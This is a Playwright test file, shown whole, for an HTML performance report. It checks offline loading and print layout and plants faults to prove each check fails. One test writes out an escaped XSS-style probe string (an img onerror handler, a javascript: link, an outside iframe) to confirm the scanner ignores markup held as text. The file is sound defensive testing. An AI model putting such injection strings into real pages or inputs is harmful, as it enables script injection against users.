    if (share < COVERS(c.id)) r.problems.push(`${where}: drawn across ${(100 * share).toFixed(0)} % of its box, on ${onScreen ? 'the tab on screen' : 'a tab not on screen'}`);
    else if (!onScreen) r.onOtherTabs.push(c.id);
  }
  return r;
}

/**
 * An hour of requests in the heatmap, 14,400 cells: which tenths of its plot have no cell in the very frame a print takes.
 * ECharts draws a series of 3,000 marks and more in parts, one a frame (F-251). Read by a listener of the print media query
 * behind the report's own, so that no frame passes between the two.
 */
async function emptyTenthsOfALongHeatmap(page: Page): Promise<string[]> {
  await page.click('.tab-btn[data-tab="timeline"]');
  await page.waitForTimeout(600);
  await page.evaluate(() => {
    const w = window as any; const seconds = 3600; const start = Date.UTC(2026, 0, 5, 10);
    const cells = Array.from({ length: seconds }, (_, t) => Array.from({ length: 8 }, (_n, b) => ((t + b) % 2 ? 0 : 1 + (t % 9))));
    w.initHeatmapChart({ heatmapData: { bins: ['0-50', '50-100', '100-200', '200-300', '300-500', '500-1000', '1000-2000', '2000+'],
      timestamps: Array.from({ length: seconds }, (_, t) => start + t * 1000), perSampler: { [w.getVisibleSamplerNames()[0]]: cells } } });
  });
  await page.click('.tab-btn[data-tab="summary"]');
  await page.waitForTimeout(600);
  await page.evaluate(() => {
    const w = window as any;
    window.matchMedia('print').addEventListener('change', (e) => {
      if (!e.matches || w.__tenths) return;
      const canvas = document.querySelector('#heatmap-chart canvas') as HTMLCanvasElement;
      const s = canvas.width / canvas.clientWidth; const x0 = 80 * s; const width = canvas.width - 110 * s;
      const image = canvas.getContext('2d')!.getImageData(0, Math.round(20 * s), canvas.width, Math.round(canvas.height - 100 * s));
      w.__width = canvas.clientWidth;
      w.__tenths = Array.from({ length: 10 }, (_, n) => {
        let coloured = 0;
        for (let x = Math.ceil(x0 + (n * width) / 10); x < x0 + ((n + 1) * width) / 10; x++) for (let y = 0; y < image.height; y += 3) {
          const i = 4 * (y * image.width + x); const d = image.data;
          if (d[i + 3] > 0 && Math.max(d[i], d[i + 1], d[i + 2]) - Math.min(d[i], d[i + 1], d[i + 2]) > 60) coloured++;
        }
        return coloured;
      });
    });
  });
  await page.pdf(PRINT);
  const seen = await page.evaluate(() => ({ tenths: (window as any).__tenths as number[], width: (window as any).__width as number }));
  if (!seen.tenths) return ['the print media query told nothing'];
  if (seen.width < 400) return [`the heatmap was ${seen.width} px wide on paper`];
  return seen.tenths.map((n, i) => (n ? '' : `no cell between ${i * 6} and ${i * 6 + 6} minutes of the hour`)).filter(Boolean);
}

/** The charts of no time: a zoom on the others leaves them as they are. */
const NOT_OVER_TIME = ['percentile-bar-chart', 'error-by-type-chart', 'error-by-sampler-chart'];

/**
 * The Summary chart zoomed to the middle half of the run, and the report printed before any other tab was opened: which
 * charts over time are on paper at another part (Tutorial 09, "Recommendations"), or not whole. The part is read while
 * the page prints, by a listener behind the report's own, which has just drawn the tabs never opened.
 */
async function zoomedPrintProblems(page: Page, ids: string[]): Promise<string[]> {
  const want: number[] = await page.evaluate((ids) => {
    const w = window as any; const at: number[] = w.globalChartData.timestamps; const last = at[at.length - 1];
    const quarter = Math.floor((last - at[0]) / 4000); const part = [quarter, 3 * quarter];
    w.chartGranularity = 1000;   // at 1 s a part is shown as it is, on every chart
    w.echarts.getInstanceByDom(document.getElementById('summary-response-time-chart'))
      .dispatchAction({ type: 'dataZoom', startValue: at[0] + part[0] * 1000, endValue: at[0] + part[1] * 1000 });
    window.matchMedia('print').addEventListener('change', (e) => {
      if (!e.matches || w.__parts) return;
      w.__parts = ids.map((id) => {
        const chart = w.echarts.getInstanceByDom(document.getElementById(id));
        return chart ? chart.getModel().getComponent('dataZoom', 0).getValueRange().map((v: number) => (id.startsWith('compare') ? v
          : (id === 'heatmap-chart' ? w.globalChartData.heatmapData.timestamps[v] : v) - at[0]) / 1000) : null;
      });
    });
    return part;
  }, ids);
  const offered: string[] = await page.$$eval('.tab-btn', (bs) => bs.filter((b) => (b as HTMLElement).offsetParent).map((b) => (b as HTMLElement).dataset.tab!));
  const print = await printProblems(page, offered);
  const parts: (number[] | null)[] | undefined = await page.evaluate(() => (window as any).__parts);
  if (!parts) return ['the print media query told nothing'];
  return parts.map((p, i) => (!p ? `${ids[i]}: no chart was made` : p.some((v, end) => Math.abs(v - want[end]) > 0.5)
    ? `${ids[i]}: printed at ${p.map((v) => v.toFixed(0)).join('..')} s, zoomed to ${want.join('..')} s` : '')).filter(Boolean).concat(print.problems, print.cutText);
}

/* ---------------------------------------------------------------- the tests */

test.describe('W22: offline and print (M-WIR-DISPLAY-04)', () => {
  test('[WIR-W22-001] no address outside the file in any built report', async () => {
    const reports = wirReports(RESULTS);
    const missing = REQUIRED_FIXTURES.filter((id) => !reports.includes(getReportPath(id)));
    expect(missing, 'fixtures the scan did not recognise as WIR reports').toEqual([]);
    const problems = reports.flatMap(staticProblems);
    test.info().annotations.push({ type: 'scanned', description: `${reports.length} WIR reports` });
    expect(problems, show(problems)).toEqual([]);
  });

  // A check id never moves (the test system's playbook): the 26 fixtures this family first printed keep the ids they
  // had, in this order, and a fixture added to REQUIRED_FIXTURES since takes the next number after the family's highest
  // (WIR-W22-031), in the order the list names it. Numbered by place in the list, E36 took CMP's WIR-W22-021 and K2 the
  // fixed WIR-W22-028 (M-WIR-CALCULATIONS-01).
  const FIRST_PRINTED = ['E02', 'E05', 'E06', 'E07', 'E08', 'E09', 'E10', 'E11', 'E12', 'E19', 'E25', 'E26', 'E27', 'E28',
    'E29', 'E31', 'E33', 'E34', 'E35', 'CMP', 'CMP31', 'CMPK', 'CMPX', 'CMPH', 'K1', 'K2'];
  const addedSince = REQUIRED_FIXTURES.filter((id) => !FIRST_PRINTED.includes(id));
  const fixtureCheckId = (id: string) => {
    const n = FIRST_PRINTED.indexOf(id);
    return `WIR-W22-${String(n >= 0 ? n + 2 : 32 + addedSince.indexOf(id)).padStart(3, '0')}`;
  };
  REQUIRED_FIXTURES.forEach((id) => {
    const checkId = fixtureCheckId(id);
    test(`[${checkId}] ${id}: opened with the network blocked it draws every chart; printed, every tab is there, no control, no chart cut`, async ({ browser, browserName }) => {
      const file = getReportPath(id);
      const o = await openOffline(browser, file);
      try {
        const page = o.page;
        const offered: string[] = await page.$$eval('.tab-btn', (bs) => bs.filter((b) => (b as HTMLElement).offsetParent).map((b) => (b as HTMLElement).dataset.tab!));
        const drawn = await chartsDrawnProblems(page, chartSet(file));
        if (browserName !== 'chromium') {
          const offline = requestProblems(o, file).concat(drawn);
          test.info().annotations.push({ type: 'not printed', description: NO_PDF });
          expect(offline, show(offline)).toEqual([]);
          return;
        }
        const pr = await printProblems(page, offered);
        const hasServerSeries = await page.evaluate(() => !!document.querySelector('#tab-server .wir-row-toggle'));
        const extra = await detailAndServerProblems(page, hasServerSeries);
        const problems = requestProblems(o, file).concat(drawn, pr.problems, extra);
        test.info().annotations.push({ type: 'printed', description: `${pr.pages} pages; whole on other tabs ${pr.onOtherTabs.length}; cut ${pr.cut.join(' ')}; controls ${pr.controls.join(' ')}` });
        expect(problems, show(problems)).toEqual([]);
        expect(pr.activeCharts + pr.cut.length, 'charts on the tab on screen, read in the PDF').toBeGreaterThan(0);

        expect(pr.onOtherTabs.length, 'charts of the other tabs, read whole in the PDF').toBeGreaterThan(0);

        // Pinned as measured on 2026-12-22, each naming its candidate, so the day it changes shows here.
        // C-0259: controls print. A kind not on today's list is a new problem, not the candidate's.
        expect(pr.controls.filter((k) => !PRINTED_CONTROLS_TODAY.includes(k)), `${CANDIDATE_CONTROLS}: a control kind that did not print on 2026-12-22`).toEqual([]);
        expect(pr.controls.length, `${CANDIDATE_CONTROLS}: controls printed`).toBeGreaterThan(0);
        // C-0260: the Compare tab, hidden on a run with no baseline, prints its empty headings, table and charts.
        const hasBaseline = fs.existsSync(path.join(path.dirname(file), 'baseline.json'));
        expect(pr.hiddenTabsPrinted, `${CANDIDATE_HIDDEN_TAB}: tabs not offered on screen, printed`).toEqual(hasBaseline ? [] : ['compare']);
        // C-0263: a chart a page break cuts in two.
        expect(pr.cut.filter((c) => !(CUT_BY_THE_FONT[id] || []).includes(c)), `${CANDIDATE_CUT}: ${pr.cutText.join('; ')}`).toEqual(CUT_TODAY[id] || []);
      } finally {
        await o.context.close();
      }
    });
  });

  test('[WIR-W22-028] the printed E02 as measured: its controls and their labels in the PDF (C-0259), and the charts of the tabs not on screen', async ({ browser, browserName }) => {
    test.skip(browserName !== 'chromium', NO_PDF);
    const file = getReportPath('E02');
    const o = await openOffline(browser, file);
    try {
      const offered: string[] = await o.page.$$eval('.tab-btn', (bs) => bs.filter((b) => (b as HTMLElement).offsetParent).map((b) => (b as HTMLElement).dataset.tab!));
      const pr = await printProblems(o.page, offered);
      expect(pr.controls, CANDIDATE_CONTROLS).toEqual(['button#addAssertBtn', 'button#cbModeToggle', 'button#copyAssertsFileBtn',
        'button#copyAssertsOnlyBtn', 'button#copyVerdictBtn', 'button#darkModeToggle', 'button#editDocumentBtn',
        'button#emptyAddAssertBtn', 'button#emptyGenerateBtn', 'button#generateAssertsBtn', 'button#openFileBtn',
        'button#saveAssertsBtn', 'button.filter-toggle-btn', 'button.wir-btn', 'button.wir-tree-toggle', 'button.wir-type-card', 'textarea#notesTextarea']);
      expect(pr.controlLabels, `${CANDIDATE_CONTROLS}: control labels the PDF's text holds`).toEqual(PRINTED_LABELS_E02);
      // every chart outside the Summary tab: the Timeline's nine and the Errors tab's three
      expect(pr.onOtherTabs.sort()).toEqual(['bytes-throughput-chart', 'connect-latency-chart', 'error-by-sampler-chart',
        'error-by-type-chart', 'error-rate-chart', 'error-timeline-chart', 'heatmap-chart', 'percentile-bar-chart',
        'response-codes-chart', 'response-time-chart', 'scatter-chart', 'throughput-chart']);
    } finally {
      await o.context.close();
    }
  });

  // Whatever tab is on screen when the reader prints, its charts and those of every other tab print whole (F-251).
  for (const [n, id, tab, active, rest] of [
    ['029', 'E02', 'timeline', 9, ['error-by-sampler-chart', 'error-by-type-chart', 'error-timeline-chart', 'summary-response-time-chart']],
    ['030', 'E02', 'errors', 3, ['bytes-throughput-chart', 'connect-latency-chart', 'error-rate-chart', 'heatmap-chart', 'percentile-bar-chart',
      'response-codes-chart', 'response-time-chart', 'scatter-chart', 'summary-response-time-chart', 'throughput-chart']],
    ['031', 'CMP', 'compare', 2, null],
  ] as [string, string, string, number, string[] | null][]) {
    test(`[WIR-W22-${n}] printed with the ${tab} tab on screen, its charts and those of the other tabs are whole (${id})`, async ({ browser, browserName }) => {
      test.skip(browserName !== 'chromium', NO_PDF);
      const o = await openOffline(browser, getReportPath(id));
      try {
        const offered: string[] = await o.page.$$eval('.tab-btn', (bs) => bs.filter((b) => (b as HTMLElement).offsetParent).map((b) => (b as HTMLElement).dataset.tab!));
        await o.page.click(`.tab-btn[data-tab="${tab}"]`);
        await o.page.waitForTimeout(800);
        const pr = await printProblems(o.page, offered, tab);
        expect(pr.problems.concat(pr.cutText), show(pr.problems.concat(pr.cutText))).toEqual([]);
        expect(pr.activeCharts, `the ${tab} tab's charts read in the PDF`).toBe(active);
        if (rest) expect(pr.onOtherTabs.sort(), 'the other tabs\' charts, whole').toEqual(rest);
        else expect(pr.onOtherTabs.length, 'the other tabs\' charts, whole').toBeGreaterThan(0);
      } finally {
        await o.context.close();
      }
    });
  }
});

/** Measured 2026-12-22. "Download report-annotations.json" prints too, but the page also writes those words as text, so
 *  they cannot tell the button from the sentence. */
const PRINTED_LABELS_E02 = ['+ Add assert', '+ Add your first assert', '+ Assert from chart', 'Copy Summary', 'Copy Verdict',
  'Copy assertions', 'Copy file', 'Edit document…', 'Generate from run…', 'Generate from this run…', 'Open file…'];

test('[WIR-W22-113] printed with a zoom, every chart over time is at the part zoomed to, those of the tabs never opened too (CMP)', async ({ browser, browserName }) => {
  test.skip(browserName !== 'chromium', NO_PDF);
  const file = getReportPath('CMP');
  const o = await openOffline(browser, file);
  try {
    const problems = await zoomedPrintProblems(o.page, chartSet(file).filter((id) => !NOT_OVER_TIME.includes(id)));
    expect(problems, show(problems)).toEqual([]);
    expect(o.errors).toEqual([]);
  } finally {
    await o.context.close();
  }
});

test.describe('W22: a long run on paper (F-251)', () => {
  test('[WIR-W22-111] the heatmap of an hour is printed to its last minute, and not its first minutes alone', async ({ browser, browserName }) => {
    test.skip(browserName !== 'chromium', NO_PDF);
    const o = await openOffline(browser, getReportPath('E02'));
    try {
      const empty = await emptyTenthsOfALongHeatmap(o.page);
      expect(empty, show(empty)).toEqual([]);
      expect(o.errors).toEqual([]);
    } finally {
      await o.context.close();
    }
  });
});

/**
 * The columns of the printed tables that are not whole on the sheet (F-315). Under print media, at the two widths Chromium lays
 * an A4 sheet out in (its own 718 px, and 1077 px when it shrinks a page to fit): what reaches past its table's box. And in the PDF: the
 * headings of the Samplers and the Asserts table, which a cut leaves out of its text.
 */
async function columnsCutOnPaper(page: Page): Promise<string[]> {
  const out: string[] = [];
  const size = page.viewportSize()!;
  const pages = readPdf(await page.pdf(PRINT)).map((p: any) => norm(p.text));
  await page.emulateMedia({ media: 'print' });
  for (const width of [718, 1077]) {
    await page.setViewportSize({ width, height: size.height });
    out.push(...await page.evaluate((w) => {
      const found: string[] = [];
      document.querySelectorAll('.table-wrapper, .wir-table-wrap').forEach((box) => {
        const edge = box.getBoundingClientRect().right + 1, table = box.querySelector('table');
        if (!table || !table.tHead || !box.getClientRects().length) return;
        const past = new Set<string>();
        Array.from(table.rows).slice(0, 60).forEach((tr) => {
          if (tr.cells.length !== table.tHead!.rows[0].cells.length) return;
          Array.from(tr.cells).forEach((cell, i) => {
            if (cell.getClientRects().length && cell.getBoundingClientRect().right > edge) past.add(table.tHead!.rows[0].cells[i].innerText.trim() || 'column ' + (i + 1));
          });
        });
        if (past.size) found.push(`at ${w} px ${table.id || table.className}: ${Array.from(past).join(', ')} past the edge`);
      });
      return found;
    }, width));
  }
  const tables: { id: string; heads: string[] }[] = await page.evaluate(() => ['samplerTable', 'assertsTable'].map((id) => document.getElementById(id))
    .filter((t): t is HTMLTableElement => !!t && t.getClientRects().length > 0)
    .map((t) => ({ id: t.id, heads: Array.from(t.tHead!.rows[0].cells).filter((c) => c.getClientRects().length).map((c) => c.innerText.trim()).filter(Boolean) })));
  for (const t of tables) {
    const missing = pages.map((text: string) => t.heads.filter((h) => !text.includes(norm(h))));
    const best = missing.sort((a: string[], b: string[]) => a.length - b.length)[0];
    if (best.length) out.push(`${t.id}: ${best.join(', ')} is not in the PDF beside its other headings`);
  }
  await page.emulateMedia({ media: null });
  await page.setViewportSize(size);
  return out;
}

test.describe('W22: tables on paper (F-315)', () => {
  // E02 many requests, E25 every kind of rule, K1 long names, K2 another tool's tables, CMP the Compare table
  ['E02', 'E25', 'K1', 'K2', 'CMP'].forEach((id, i) => {
    test(`[WIR-W22-${115 + i}] [R] every column of every table is on the sheet (${id})`, async ({ browser, browserName }) => {
      test.skip(browserName !== 'chromium', NO_PDF);
      const o = await openOffline(browser, getReportPath(id));
      try {
        const cut = await columnsCutOnPaper(o.page);
        expect(cut, show(cut)).toEqual([]);
      } finally {
        await o.context.close();
      }
    });
  });
});

/* ---------------------------------------------------------------- planted faults */

/** A copy of a report with one thing changed: a planted fault. */
function mutant(source: string, change: (html: string) => string, dir: string, name: string, withSidecar = true): string {
  const html = fs.readFileSync(source, 'utf8');
  const changed = change(html);
  if (changed === html) throw new Error(`planted fault "${name}" changed nothing in ${source}`);
  fs.mkdirSync(dir, { recursive: true });
  const file = path.join(dir, `${path.basename(source, '.html')}-${name}.html`);
  fs.writeFileSync(file, changed);
  const json = source.replace(/\.html$/, '.json');
  if (fs.existsSync(json)) fs.copyFileSync(json, file.replace(/\.html$/, '.json'));
  if (withSidecar) {
    for (const f of fs.readdirSync(path.dirname(source))) if (f.endsWith('-data.js')) fs.copyFileSync(path.join(path.dirname(source), f), path.join(dir, f));
  }
  return file;
}

const once = (anchor: string | RegExp, replacement: string) => (html: string) => {
  const n = typeof anchor === 'string' ? html.split(anchor).length - 1 : (html.match(new RegExp(anchor.source, anchor.flags.includes('g') ? anchor.flags : anchor.flags + 'g')) || []).length;
  if (n !== 1) throw new Error(`the anchor ${anchor} occurs ${n} times`);
  return html.replace(anchor, replacement);
};
const ECHARTS_INLINE = /(<!-- ECharts library: inlined for self-contained report -->\s*)<script>[\s\S]*?<\/script>/;
const CDN = '<script src="https://cdn.jsdelivr.net/npm/echarts@5.5.0/dist/echarts.min.js"></script>';

test.describe('W22: each check fails on its planted fault', () => {
  const offlineRun = async (browser: Browser, file: string) => {
    const o = await openOffline(browser, file);
    try { return requestProblems(o, file).concat(await chartsDrawnProblems(o.page, chartSet(file))); } finally { await o.context.close(); }
  };
  const printRun = async (browser: Browser, file: string) => {
    const o = await openOffline(browser, file);
    try {
      const offered: string[] = await o.page.$$eval('.tab-btn', (bs) => bs.filter((b) => (b as HTMLElement).offsetParent).map((b) => (b as HTMLElement).dataset.tab!));
      const pr = await printProblems(o.page, offered);
      return pr.problems.concat(pr.cutText, pr.controls.filter((k) => !PRINTED_CONTROLS_TODAY.includes(k)).map((k) => `a control printed: ${k}`));
    } finally { await o.context.close(); }
  };
  const faults: { checkId: string; name: string; what: string; source: string; change: (h: string) => string; sidecar?: boolean;
    /** Prints in a check of its own, where printRun is not the whole of it. */ prints?: boolean;
    run: (browser: Browser, file: string) => Promise<string[]> }[] = [
    { checkId: 'WIR-W22-101', name: 'echarts-from-cdn', what: 'the inlined ECharts replaced by the template\'s CDN tag', source: 'E02',
      change: once(ECHARTS_INLINE, `$1${CDN}`), run: async (b, f) => staticProblems(f).concat(await offlineRun(b, f)) },
    { checkId: 'WIR-W22-102', name: 'outside-image-and-stylesheet', what: 'an <img> and a <link rel=stylesheet> from another site', source: 'E02',
      change: once('</title>', '</title><link rel="stylesheet" href="https://fonts.example.com/x.css"><img src="https://img.example.com/x.png" alt="">'),
      run: async (b, f) => staticProblems(f).concat(await offlineRun(b, f)) },
    { checkId: 'WIR-W22-103', name: 'css-url-and-import', what: 'a CSS background url() and an @import from another site', source: 'E02',
      change: once('<style>/* JMeter Web Insight Report', '<style>@import url(https://css.example.com/x.css); body { background: url(https://img.example.com/bg.png) }\n/* JMeter Web Insight Report'),
      run: async (_b, f) => staticProblems(f) },
    { checkId: 'WIR-W22-104', name: 'sidecar-missing', what: 'a sidecar report copied without its -data.js', source: 'E19',
      change: once('<title>', '<title>sidecar missing: '), sidecar: false, run: offlineRun },
    { checkId: 'WIR-W22-105', name: 'print-css-removed', what: 'the @media print block never applies', source: 'E02',
      change: once('@media print {\n    body {', '@media not all {\n    body {'), run: printRun },
    { checkId: 'WIR-W22-106', name: 'tab-bar-printed', what: 'the print stylesheet no longer hides the tab bar', source: 'E02',
      change: once('    /* Controls that do nothing on paper. */\n    .tab-nav,\n', '    /* Controls that do nothing on paper. */\n'), run: printRun },
    { checkId: 'WIR-W22-107', name: 'summary-chart-blank', what: 'the Summary chart\'s canvas hidden on paper', source: 'E02',
      change: once('</title>', '</title><style>@media print { #summary-response-time-chart canvas { visibility: hidden !important } }</style>'), run: printRun },
    { checkId: 'WIR-W22-108', name: 'summary-chart-taller-than-a-page', what: 'the Summary chart\'s box made taller than a sheet on paper', source: 'E02',
      change: once('</title>', '</title><style>@media print { #summary-response-time-chart { height: 2400px !important } }</style>'), run: printRun },
    { checkId: 'WIR-W22-120', name: 'samplers-table-too-wide', what: 'the Samplers table wider than the sheet (F-315)', source: 'E02', prints: true,
      change: once('</title>', '</title><style>@media print { #samplerTable { width: 2400px !important } }</style>'), run: async (b, f) => {
        const o = await openOffline(b, f);
        try { return await columnsCutOnPaper(o.page); } finally { await o.context.close(); }
      } },
    { checkId: 'WIR-W22-110', name: 'charts-painted-a-frame-late', what: 'the charts resized for paper are painted in the next frame, as ECharts does it (F-251)', source: 'E02', prints: true,
      change: once('c.getZr().flush();', ''), run: async (b, f) => (await printRun(b, f)).filter((p) => p.includes('a tab not on screen')) },
    { checkId: 'WIR-W22-112', name: 'long-heatmap-in-parts', what: 'a long heatmap goes on paper with the part ECharts draws in the first frame (F-251)', source: 'E02', prints: true,
      change: once('            drawInOneGo(c);\n', ''), run: async (b, f) => {
        const o = await openOffline(b, f);
        try { return (await emptyTenthsOfALongHeatmap(o.page)).filter((p) => p.startsWith('no cell between')); } finally { await o.context.close(); }
      } },
    { checkId: 'WIR-W22-114', name: 'whole-run-beside-a-zoom', what: 'a chart drawn for paper opens at the whole run beside the zoomed ones (F-390)', source: 'E02', prints: true,
      change: once('        var ends = zoomOnAxis(chart, timeWindow);\n', '        return zoom;\n'), run: async (b, f) => {
        const o = await openOffline(b, f);
        try { return (await zoomedPrintProblems(o.page, ['response-time-chart', 'heatmap-chart'])).filter((p) => p.includes('zoomed to')); } finally { await o.context.close(); }
      } },
  ];
  for (const f of faults) {
    test(`[${f.checkId}] planted on ${f.source}: ${f.name}, ${f.what}`, async ({ browser, browserName }, testInfo) => {
      test.skip((f.run === printRun || f.prints) && browserName !== 'chromium', NO_PDF);
      const file = mutant(getReportPath(f.source), f.change, testInfo.outputPath('planted'), f.name, f.sidecar !== false);
      const d = await f.run(browser, file);
      testInfo.annotations.push({ type: 'found', description: `${d.length} problems; first: ${d[0] || 'none'}` });
      expect(d.length, `the check found nothing wrong with planted fault ${f.name}`).toBeGreaterThan(0);
    });
  }

  // The other side of 101-103: markup a report holds as text loads nothing, so the scan must not read it as a tag. A
  // sampler or a message named `<img src=x>` is written escaped, between tags and inside a quoted value (a title), and
  // a sampler named "İ" before the scripts must not move where a script ends. The error tier's N21-N25 run carries 120
  // such names and 61 "İ" (M-WIR-ROBUSTNESS-02): the scan read each name as an address, and report.js as markup.
  test('[WIR-W22-109] planted on E02: hostile markup as text and in a quoted value, and "İ" before the scripts: the scan finds nothing', async ({}, testInfo) => {
    const hostile = '&lt;img src=x onerror=&quot;window.__wirPwned=1&quot;&gt; &lt;a href=&quot;javascript:window.__wirPwned=1&quot;&gt;x&lt;/a&gt; &lt;iframe src=&quot;../outside.html&quot;&gt;&lt;/iframe&gt; &lt;div style=&quot;background:url(img.png)&quot;&gt; ' + 'İ'.repeat(100);
    const file = mutant(getReportPath('E02'), once('</title>', `</title><span title="${hostile}">${hostile}</span>`),
      testInfo.outputPath('planted'), 'markup-as-text', true);
    expect(markupOf(fs.readFileSync(file, 'utf8')).markup, 'a script\'s text read as markup').not.toContain('function escapeHtml');
    expect(staticProblems(file), 'markup written as text read as an address').toEqual([]);
  });
});
